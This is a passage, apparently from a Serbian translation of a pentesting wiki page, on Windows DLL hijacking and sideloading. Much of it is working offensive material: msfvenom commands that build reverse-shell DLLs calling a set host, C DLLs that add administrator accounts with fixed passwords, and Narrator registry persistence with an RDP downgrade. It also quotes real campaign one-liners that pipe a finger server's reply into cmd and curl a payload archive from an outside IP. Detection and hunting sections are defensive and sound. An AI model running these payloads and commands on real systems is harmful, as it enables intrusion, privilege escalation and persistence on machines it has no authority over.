2. Konfiguracija postavlja **`<appDomainManagerAssembly>`** i **`<appDomainManagerType>`** , tako da runtime instancira napadačev `AppDomainManager`.
3. Zlonamerni upravljač dobija **izvršavanje pre `Main()`** unutar pouzdanog host procesa.
4. Ista konfiguracija može da primora CLR da prvo razrešava lokalne sklopove (na primer `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) i da oslabi validaciju/telemetriju runtime-a bez zakrpljivanja u memoriji.

Obrazac karakterističan za kampanje (tačno ugnježđivanje može da varira u zavisnosti od direktive / verzije CLR-a):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Zašto je ovo korisno:
- **`<probing privatePath="."/>`** zadržava razrešavanje sklopova u direktorijumu aplikacije, pretvarajući fasciklu u predvidljivu površinu za sideloading.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** premeštaju izvršavanje u napadačev kod tokom inicijalizacije CLR-a, pre nego što se pokrene legitimna logika aplikacije.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** može da omogući aplikaciji sa punim poverenjem da učita nepotpisane ili izmenjene sklopove bez greške pri proveri jakog imena.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** sprečava preusmeravanja pravilima izdavača na novije sklopove.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** čini izbor runtime-a predvidljivijim.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** je posebno zanimljiv zato što **CLR onemogućava sopstvenu ETW vidljivost** putem konfiguracije, umesto da implant zakrpi `EtwEventWrite` u memoriji.

Operativni obrazac uočen u nedavnim kampanjama:
- Faza 1 preuzima `setup.exe`, `setup.exe.config` i lokalne sklopove.
- Faza 2 kopira ih u uverljivu fasciklu **za ažuriranje u AppData** , preimenuje host u nešto poput `update.exe` i ponovo ga pokreće putem **planiranog zadatka**.
- Faza 3 proverava kontekst izvršavanja (na primer, očekivani roditeljski proces `svchost.exe` pokrenut iz Planera zadataka) pre učitavanja konačnog RAT DLL-a/izvoza.

Ideje za potragu:
- Potpisani ili na drugi način legitimni **.NET izvršni fajlovi** koji se pokreću uz sumnjive susedne datoteke **`.config`** na lokacijama u koje korisnik može da upisuje.
- Datoteke `.config` koje sadrže **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** ili **`etwEnable enabled="false"`**.
- Planirani zadaci koji ponovo pokreću preimenovane binarne datoteke za ažuriranje iz fascikli **`%LOCALAPPDATA%`** ili direktorijuma specifičnih za aplikaciju `\bin\update\`.
- Lanci roditeljskih/podređenih procesa u kojima planirani zadatak pokreće pouzdani .NET host koji odmah učitava sklopove koji nisu od proizvođača iz sopstvenog direktorijuma.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Izuzeci u redosledu pretrage DLL-ova prema Windows dokumentaciji

Određeni izuzeci od standardnog redosleda pretrage DLL-ova navedeni su u dokumentaciji za Windows:

- Kada se naiđe na **DLL koji ima isto ime kao DLL koji je već učitan u memoriju** , sistem zaobilazi uobičajenu pretragu. Umesto toga, proverava preusmeravanje i manifest, a zatim, ako ih ne pronađe, koristi DLL koji je već u memoriji. **U ovom slučaju sistem ne pretražuje DLL**.
- Ako je DLL prepoznat kao **poznati DLL** za trenutnu verziju operativnog sistema Windows, sistem će koristiti svoju verziju poznatog DLL-a, zajedno sa svim njegovim zavisnim DLL-ovima, **bez sprovođenja pretrage**. Ključ registratora **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** sadrži listu ovih poznatih DLL-ova.
- Ako **DLL ima zavisnosti**, pretraga tih zavisnih DLL-ova sprovodi se kao da su navedeni samo pomoću svojih **naziva modula**, bez obzira na to da li je početni DLL identifikovan preko pune putanje.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Eskalacija privilegija

**Uslovi**:

- Identifikujte proces koji radi ili će raditi sa **drugačijim privilegijama** (horizontalno ili lateralno kretanje) i **nema DLL**.
- Obezbedite **dozvolu za upis** u bilo koji **direktorijum** u kojem će se **tražiti** **DLL**. To može biti direktorijum izvršne datoteke ili direktorijum u sistemskoj putanji.

Ovi preduslovi se retko ispunjavaju podrazumevano: izvršne datoteke sa privilegijama obično nemaju nedostajuće DLL zavisnosti, a standardni korisnici uglavnom ne mogu da upisuju u direktorijume sistemske putanje za pretragu. Ipak, pogrešno konfigurisana okruženja mogu ispuniti oba uslova.\
Ako su uslovi ispunjeni, pogledajte projekat [UACME](https://github.com/hfiref0x/UACME). Iako mu je glavni cilj zaobilaženje UAC-a, sadrži PoC primere za otmicu DLL-ova za određene verzije operativnog sistema Windows, koje se često mogu prilagoditi direktorijumu sa dozvolom za upis koji ste pronašli.

Imajte na umu da možete **proveriti dozvole u fascikli** pomoću naredbe:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

A **dozvole za sve fascikle unutar putanje PATH možete proveriti** ovako:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Možete i da proverite uvoze izvršne datoteke i izvoze DLL-a pomoću naredbe:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Detaljan vodič o tome kako da **zloupotrebite otmicu DLL-a za eskalaciju privilegija** uz dozvolu za upis u **fasciklu sistemske putanje** potražite ovde:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Automatizovani alati

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)će proveriti da li imate dozvolu za upis u neku od fascikli unutar sistemske putanje PATH.\
Drugi zanimljivi automatizovani alati za otkrivanje ove ranjivosti su **funkcije PowerSploit-a**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ i _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Primer

Ako pronađete scenario koji se može iskoristiti, jedna od najvažnijih stvari za uspešnu eksploataciju jeste da **napravite DLL koji izvozi najmanje sve funkcije koje će izvršna datoteka iz njega uvoziti**. U svakom slučaju, imajte na umu da je otmica DLL-a korisna za [eskalaciju sa nivoa srednjeg integriteta na visok **(zaobilaženjem UAC-a)**](../../authentication-credentials-uac-and-efs/index.html#uac) ili sa[ **visokog integriteta na SYSTEM**](../index.html#from-high-integrity-to-system). Primer **kako da napravite ispravan DLL** možete pronaći u ovoj studiji o otmici DLL-ova, usmerenoj na njihovo izvršavanje: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Штавише, у **наредном одељку** можете пронаћи неке **основне шаблоне DLL-ова** који могу бити корисни као **предлошци** или за прављење **DLL-а без извоза необавезних функција**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Прављење и компајлирање DLL-ова**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Проксирање DLL-ова**

У основи, **DLL прокси** је DLL који може да **изврши ваш злонамерни код при учитавању** , али и да **излаже** и **функционише** онако **како се очекује** тако што **прослеђује све позиве правој библиотеци**.

Помоћу алатке [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) или [**Spartacus**](https://github.com/Accenture/Spartacus) можете да **наведете извршну датотеку и изаберете библиотеку** коју желите да проксirате и **генеришете проксирани DLL** или да **наведете DLL** и **генеришете проксирани DLL**.

### **Meterpreter**

**Преузми обрнуту љуску (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Преузми Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Креирај корисника (x86, нисам видео верзију за x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Сопствени

У многим случајевима, DLL који компајлирате мора да **извози сваку функцију коју увози процес-жртва**. Ако недостаје неки обавезни извоз, бинарна датотека не може да га разреши и експлоатација не успева.

<details>
<summary>Шаблон C DLL-а (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Пример C++ DLL-а за креирање корисника</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Алтернативни C DLL са улазном тачком нити</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>NativeAOT DLL са иницијализацијом покренутом извозом

Самостална **.NET NativeAOT дељена библиотека** може да се користи као постављена нативна DLL библиотека без имплементације експлицитног `DllMain`. Извезите статичке C# методе помоћу `[UnmanagedCallersOnly(EntryPoint = "...")]`; када нативни хост позове једну од ових улазних тачака које је генерисао компајлер, NativeAOT иницијализује модул, а метода `[ModuleInitializer]` покреће се пре извезеног тела C# методе. За излаз није потребна засебна инсталација .NET окружења.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL-у су и даље потребни **називи извоза и потписи компатибилни са ABI-јем** које изабрани хост заиста позива. Минимални заглавци могу бити довољни за покретање иницијализације, али недостајући извози могу спречити учитавање, а погрешан потпис може оштетити позив. Набројте увозе хоста и проверите резултат помоћу `dumpbin /exports payload.dll` пре него што преименујете излазну датотеку у назив зависности који хост очекује.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Минимални извезени NativeAOT DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Konfigurišite projekat kao samostalnu Windows izvornu deljenu biblioteku:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Postavite preimenovani DLL pored kopirane ranjive izvršne datoteke i pokrenite host kroz putanju koda koja poziva kompatibilni izvoz. Ovaj pristup s inicijalizatorom izbegava smeštanje složenih operacija direktno u `DllMain`, ali preduslovi za sideloading ostaju nepromenjeni: učitavač mora da razreši zavisnost po imenu i izabere direktorijum aplikacije, a da je prethodno ne pronađe u KnownDLLs, među već učitanim modulima, putem SxS preusmeravanja ili pomoću ograničenih zastavica `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Za uobičajene izvorne predloške pogledajte [Windows C payloads](../windows-c-payloads.md). Prva faza učitana putem sideloadinga može naknadno da izvrši [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ali to je zasebna tehnika ubacivanja, a ne deo razrešavanja DLL-a.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Otkrivanje: učitavanje biblioteka s lažnim nazivima DLL-ova

Elastic Defend 9.5.0 obogaćuje događaj učitavanja biblioteke poljem `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` kada učitana datoteka nije potpisana od strane Microsofta, a njen naziv se poklapa s keširanom evidencijom naziva Windows/sistemskih DLL-ova u Elasticu. Ovim se evidencija naziva datoteka, analiza lokacije sistema i provera potpisa premeštaju u senzor krajnje tačke, pa osnovni EQL može da se svede na:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Posmatrajte ovo obogaćivanje kao pokazatelj visoke vrednosti za dalje istraživanje, a ne kao samostalan dokaz. Pouzdanost raste kada potpisani host učita DLL iz sopstvenog direktorijuma **u koji korisnik može da upisuje** , kada DLL nije potpisan/nije pouzdan i kada `dll.Ext.relative_file_creation_time` pokazuje da je kreiran neposredno pre učitavanja. Ograničite izuzetke na tačnu kombinaciju izdavača, host procesa i instalacione putanje; nemojte globalno potiskivati naziv DLL-a koji se poklapa, jer legitimni instalacioni programi i aplikacije mogu sadržati privatne biblioteke s nazivima nalik sistemskim.<sup>[[26]](#references)</sup>

Na senzorima bez tog obogaćivanja približno ponovite ovo ponašanje povezivanjem naziva DLL-a koji se poklapa s putanjom učitavanja koja nije sistemska, nedostajućim/nepouzdanim Microsoft potpisom i kratkim intervalom između kreiranja datoteke i njenog učitavanja. Za to je potrebna održavana evidencija naziva DLL-ova i usko definisani izuzeci za `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` i druge odobrene putanje za instalaciju.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Studija slučaja: otmica Narrator OneCore TTS lokalizacione DLL biblioteke (pristupačnost/pomoćne tehnologije)

Windows Narrator.exe i dalje pri pokretanju proverava predvidljivu lokalizacionu DLL biblioteku specifičnu za jezik, koja se može oteti radi izvršavanja proizvoljnog koda i održavanja prisustva.<sup>[[7]](#references)</sup>

Ključne činjenice
- Putanja provere (trenutne verzije): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Zastarela putanja (starije verzije): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Ako se na putanji OneCore nalazi DLL kojim upravlja napadač i u koji može da se upisuje, on se učitava i izvršava se `DllMain(DLL_PROCESS_ATTACH)`. Izvozi nisu potrebni.

Istraživanje pomoću Procmon-a
- Filter: `Process Name is Narrator.exe` i `Operation is Load Image` ili `CreateFile`.
- Pokrenite Narrator i zabeležite pokušaj učitavanja navedene putanje.

Minimalni DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Tišina u pogledu OPSEC-a
- Naivno preuzimanje kontrole će govoriti/isticati elemente korisničkog interfejsa. Da bi ostalo nečujno, pri priključivanju nabrojte niti Naratora, otvorite glavnu nit (`OpenThread(THREAD_SUSPEND_RESUME)`) i suspendujte je pomoću `SuspendThread`; nastavite u sopstvenoj niti. Pogledajte PoC za kompletan kod.<sup>[[8]](#references)</sup>

Pokretanje i održavanje pristupa putem konfiguracije pristupačnosti
- Korisnički kontekst (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SISTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Uz navedeno, pokretanjem Naratora učitava se ubačeni DLL. Na bezbednoj radnoj površini (ekranu za prijavu), pritisnite CTRL+WIN+ENTER da biste pokrenuli Naratora; vaš DLL se izvršava kao SYSTEM na bezbednoj radnoj površini.

Izvršavanje SYSTEM-a pokrenuto RDP-om (lateralno kretanje)
- Dozvolite klasični RDP bezbednosni sloj: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Povežite se sa hostom putem RDP-a, a zatim na ekranu za prijavu pritisnite CTRL+WIN+ENTER da biste pokrenuli Naratora; vaš DLL se izvršava kao SYSTEM na bezbednoj radnoj površini.
- Izvršavanje se zaustavlja kada se RDP sesija zatvori — odmah izvršite ubrizgavanje/migraciju.

Donesite sopstveni alat za pristupačnost (BYOA)
- Možete klonirati unos registra ugrađenog alata za pristupačnost (AT) (npr. CursorIndicator), izmeniti ga tako da upućuje na proizvoljnu binarnu datoteku/DLL, uvesti ga, a zatim postaviti `configuration` na ime tog AT-a. Time se omogućava izvršavanje proizvoljnog koda preko okvira za pristupačnost.

Napomene
- Za upisivanje u `%windir%\System32` i menjanje vrednosti HKLM potrebna su administratorska prava.
- Sva logika korisnog tereta može da se nalazi u `DLL_PROCESS_ATTACH`; izvozi nisu potrebni.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Studija slučaja: CVE-2025-1729 – eskalacija privilegija pomoću TPQMAssistant.exe

Ovaj slučaj prikazuje **otmicu fantomskog DLL-a** u Lenovo TrackPoint Quick Menu-u (`TPQMAssistant.exe`), evidentiranu kao **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Detalji ranjivosti

- **Komponenta**: `TPQMAssistant.exe` koji se nalazi u `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Planirani zadatak**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` pokreće se svakog dana u 9:30 pod kontekstom prijavljenog korisnika.
- **Dozvole direktorijuma**: `CREATOR OWNER` ima dozvolu upisivanja, što lokalnim korisnicima omogućava da postavljaju proizvoljne datoteke.
- **Ponašanje pri pretrazi DLL-ova**: Pokušava prvo da učita `hostfxr.dll` iz radnog direktorijuma i beleži „NAME NOT FOUND” ako datoteka nedostaje, što ukazuje na prioritet pretrage lokalnog direktorijuma.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementacija eksploatacije

Napadač može da postavi zlonamerni `hostfxr.dll` stub u isti direktorijum, iskorišćavajući nedostajući DLL za izvršavanje koda u kontekstu korisnika:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Tok napada

1. Kao standardni korisnik, smestite `hostfxr.dll` u `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Sačekajte da se zakazani zadatak pokrene u 9:30 ujutru u kontekstu trenutnog korisnika.
3. Ako je administrator prijavljen kada se zadatak izvrši, zlonamerni DLL se pokreće u administratorskoj sesiji sa srednjim nivoom integriteta.
4. Kombinujte standardne tehnike zaobilaženja UAC-a da biste se sa srednjeg nivoa integriteta podigli na privilegije SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Studija slučaja: MSI dropper sa prilagođenom akcijom + bočno učitavanje DLL-a preko potpisanog hosta (wsc_proxy.exe)

Akteri pretnji često kombinuju dropper-e zasnovane na MSI-ju sa bočnim učitavanjem DLL-a kako bi izvršavali korisne sadržaje u okviru pouzdanog, potpisanog procesa.<sup>[[10]](#references)</sup>

Pregled lanca
- Korisnik preuzima MSI. Prilagođena akcija se neprimetno pokreće tokom grafičke instalacije (npr. LaunchApplication ili akcija VBScript-a) i rekonstruiše sledeću fazu iz ugrađenih resursa.
- Dropper upisuje legitimnu, potpisanu EXE datoteku i zlonamerni DLL u isti direktorijum (primer para: wsc_proxy.exe potpisan od strane Avasta + wsc.dll pod kontrolom napadača).
- Kada se potpisana EXE datoteka pokrene, redosled pretrage DLL-ova u operativnom sistemu Windows prvo učitava wsc.dll iz radnog direktorijuma, čime se izvršava kod napadača u okviru potpisanog nadređenog procesa (ATT&CK T1574.001).

Analiza MSI-ja (na šta obratiti pažnju)
- Tabela CustomAction:
  - Potražite stavke koje pokreću izvršne datoteke ili VBScript. Primer sumnjivog obrasca: LaunchApplication koji izvršava ugrađenu datoteku u pozadini.
  - U programu Orca (Microsoft Orca.exe) pregledajte tabele CustomAction, InstallExecuteSequence i Binary.
- Ugrađeni/razdvojeni korisni sadržaji u MSI CAB arhivi:
  - Administrativno izdvajanje: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Ili upotrebite lessmsi: lessmsi x package.msi C:\out
  - Potražite više malih fragmenata koji se spajaju i dešifruju pomoću prilagođene akcije VBScript-a. Uobičajen tok:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktično bočno učitavanje pomoću wsc_proxy.exe
- Smestite ove dve datoteke u istu fasciklu:
  - wsc_proxy.exe: legitimni potpisani host (Avast). Proces pokušava da učita wsc.dll po imenu iz svog direktorijuma.
  - wsc.dll: DLL napadača. Ako nisu potrebni određeni izvozi, DllMain može biti dovoljan; u suprotnom, napravite proxy DLL i prosledite potrebne izvoze originalnoj biblioteci, a istovremeno pokrenite korisni sadržaj u DllMain-u.
- Napravite minimalni DLL korisnog sadržaja:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Ako su potrebni izvozi, upotrebite okvir za proxyovanje (npr. DLLirant/Spartacus) da biste generisali DLL koji prosleđuje pozive, a ujedno izvršava i vaš korisni sadržaj.

- Ova tehnika se oslanja na razrešavanje naziva DLL-ova u host binarnoj datoteci. Ako host koristi apsolutne putanje ili bezbedne zastavice za učitavanje (npr. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), otmica možda neće uspeti.
- KnownDLLs, SxS i prosleđeni izvozi mogu uticati na redosled prvenstva i moraju se uzeti u obzir pri izboru host binarne datoteke i skupa izvoza.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Potpisane trojke + šifrovani sadržaji (studija slučaja ShadowPad)

Check Point je opisao kako Ink Dragon postavlja ShadowPad koristeći **trojku od tri datoteke** da bi se stopio s legitimnim softverom, a istovremeno zadržao osnovni sadržaj šifrovanim na disku:<sup>[[12]](#references)</sup>

1. **Potpisana host EXE datoteka** – zloupotrebljavaju se dobavljači kao što su AMD, Realtek ili NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Napadači preimenuju izvršnu datoteku tako da izgleda kao Windows binarna datoteka (na primer `conhost.exe`), ali Authenticode potpis ostaje važeći.
2. **Zlonamerna DLL datoteka za učitavanje** – postavlja se pored EXE datoteke, pod očekivanim imenom (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL je obično MFC binarna datoteka zamaskirana okvirom ScatterBrain; njen jedini zadatak je da pronađe šifrovani blob, dešifruje ga i reflektivno mapira ShadowPad.
3. **Šifrovani blob sadržaja** – često se čuva kao `<name>.tmp` u istom direktorijumu. Nakon mapiranja dešifrovanog sadržaja u memoriju, program za učitavanje briše TMP datoteku da bi uništio forenzičke dokaze.

Napomene o taktikama:

* Preimenovanje potpisane EXE datoteke (uz zadržavanje originalnog `OriginalFileName` u PE zaglavlju) omogućava joj da se lažno predstavi kao Windows binarna datoteka, a da pritom zadrži potpis dobavljača. Zato oponašajte naviku Ink Dragon-a da postavlja binarne datoteke koje izgledaju kao `conhost.exe`, a zapravo su AMD/NVIDIA uslužni programi.
* Pošto izvršna datoteka ostaje pouzdana, većina kontrola dozvoljenih lista zahteva samo da vaša zlonamerna DLL datoteka bude pored nje. Usredsredite se na prilagođavanje DLL datoteke za učitavanje; potpisani roditeljski proces obično može da se pokrene bez izmena.
* ShadowPad-ov dešifrator očekuje da se TMP blob nalazi pored programa za učitavanje i da može da se upisuje u njega kako bi obrisao sadržaj datoteke nakon mapiranja. Ostavite direktorijum upisivim dok se sadržaj ne učita; kada se nađe u memoriji, TMP datoteka može bezbedno da se izbriše radi OPSEC-a.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Payload ugrađen u izmenjeni host izvršni fajl

Za razliku od rasporeda sa bočnim učitavanjem i zasebnim šifrovanim blobom, ova varijanta čuva XOR-om šifrovani shellcode **unutar izmenjenog host izvršnog fajla**. Kada izvršni fajl bočno učita susedni loader DLL, DLL čita i dešifruje ugrađenu fazu i pokreće je u memoriji. Potrebna su oba fajla: zamenom izmenjenog izvršnog fajla neizmenjenom kopijom uklanja se ugrađena faza. Ne pretpostavljajte da je host zadržao originalni potpis ili hash.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS program za postavljanje + lanac bočnog učitavanja arhive (finger → tar/curl → WMI)

Operateri kombinuju bočno učitavanje DLL-a sa LOLBAS-om, tako da je jedini prilagođeni artefakt na disku zlonamerna DLL datoteka pored pouzdane EXE datoteke:<sup>[[1]](#references)</sup>

- **Program za učitavanje udaljenih komandi (Finger):** Skriveni PowerShell pokreće `cmd.exe /c`, preuzima komande sa Finger servera i prosleđuje ih u `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` preuzima tekst preko TCP/79; `| cmd` izvršava odgovor servera, što operaterima omogućava da menjaju drugu fazu na strani servera.

- **Ugrađeno preuzimanje/raspakivanje:** Preuzmite arhivu sa bezazlenom ekstenzijom, raspakujte je i smestite cilj za bočno učitavanje zajedno sa DLL-om u nasumičnu fasciklu `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` skriva prikaz napretka i prati preusmeravanja; `tar -xf` koristi Windows-ov ugrađeni tar.

- **Pokretanje putem WMI/CIM-a:** Pokrenite EXE pomoću WMI-ja kako bi telemetrija prikazivala proces koji je kreirao CIM dok učitava DLL iz istog direktorijuma:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Radi sa binarnim datotekama koje daju prednost lokalnim DLL-ovima (npr. `intelbq.exe`, `nearby_share.exe`); sadržaj (npr. Remcos) pokreće se pod pouzdanim imenom.

- **Lov na pretnje:** Aktivirajte upozorenje za `forfiles` kada se istovremeno pojave `/p`, `/m` i `/c`; takva kombinacija je neuobičajena izvan administratorskih skripti.


